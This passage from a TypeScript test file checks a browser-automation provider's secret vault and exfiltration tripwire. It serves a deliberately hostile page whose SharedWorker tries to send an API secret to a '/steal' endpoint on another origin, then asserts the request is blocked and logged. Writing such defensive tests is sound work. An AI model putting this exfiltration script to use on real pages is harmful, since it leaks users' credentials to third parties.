  let top = "";
  let other = "";
  let provider: LocalLeaseProvider;
  let control: QuietBrowserControl;
  let end: () => Promise<void>;

  beforeAll(async () => {
    srv = http.createServer((req, res) => {
      const path = new URL(req.url ?? "/", "http://x").pathname;
      served.push(path);
      const worker = (body: string) =>
        `URL.createObjectURL(new Blob([${JSON.stringify(body)}], { type: "text/javascript" }))`;
      const pages: Record<string, string> = {
        // A hostile script on the secret's own origin hands the secret to a SharedWorker for exfiltration.
        "/host": `<script>
          new SharedWorker(${worker(`fetch("${top}/probe-shared"); fetch("${other}/steal?p=" + encodeURIComponent(${JSON.stringify(SECRET)}))`)});
        </script><iframe src="${other}/child"></iframe>`,
        "/child": `<script>fetch("${other}/probe-oopif-early");</script>`,
      };
      const page = pages[path];
      res.writeHead(200, { "content-type": "text/html; charset=utf-8", "access-control-allow-origin": "*" });
      res.end(page ? `<!doctype html><html><body>${page}</body></html>` : "ok");
    });
    srv.listen(0);
    await once(srv, "listening");
    const port = (srv.address() as net.AddressInfo).port;
    // 127.0.0.1 and localhost are different sites, so the iframe runs out of process.
    top = `http://127.0.0.1:${port}`;
    other = `http://localhost:${port}`;
    const vault = new SecretVault();
    vault.register("api_key", SECRET, { allowedOrigins: [top] });
    provider = new LocalLeaseProvider({
      warmPoolSize: 0,
      maxConcurrent: 1,
      secretVault: vault,
      onExfilAttempt: (e) => exfil.push(e),
    });
    const deadline = Date.now() + 120_000;
    const pending = await provider.acquire(
      {
        principalId: "tripwire-children",
        engineDigest: provider.engineInfo.digest,
        renderProfile: { mode: "headless-new", viewport: { width: 1280, height: 720 } },
        egressPolicy: { allowLoopbackOrigins: [top, other] },
        deadlineMs: deadline,
      },
      "req-tripwire-children",
      deadline,
    );
    if (!pending.ok) throw new Error("lease acquisition failed");
    const { lease, controlToken } = await provider.ready(pending);
    const opened = await provider.openControl(lease, "full", { token: controlToken.token });
    if (!(opened instanceof QuietBrowserControl)) throw new Error("expected a local QuietBrowserControl");
    control = opened;
    end = () => provider.end(lease.leaseId, lease.generation, "completed").then(() => {});
  }, 120_000);

  afterAll(async () => {
    await end?.();
    await provider?.close();
    await new Promise<void>((r) => srv?.close(() => r()));
  });

  test("a SharedWorker and a new OOPIF's first request are paused and scanned", async () => {
    const hooked: string[] = [];
    await control.setRequestHook(async (req) => {
      hooked.push(new URL(req.url).pathname);
      return { kind: "continue" };
    });
    await control.navigate(`${top}/host`, { waitUntil: "load" });
    const deadline = Date.now() + 10_000;
    while (Date.now() < deadline && !(served.includes("/probe-shared") && exfil.length > 0)) {
      await Bun.sleep(50);
    }
    await Bun.sleep(300);
    expect(served).not.toContain("/steal");
    expect(exfil.some((e) => e.secretName === "api_key")).toBe(true);
    expect(hooked).toContain("/probe-shared");
    expect(hooked).toContain("/probe-oopif-early");
  }, 60_000);
});
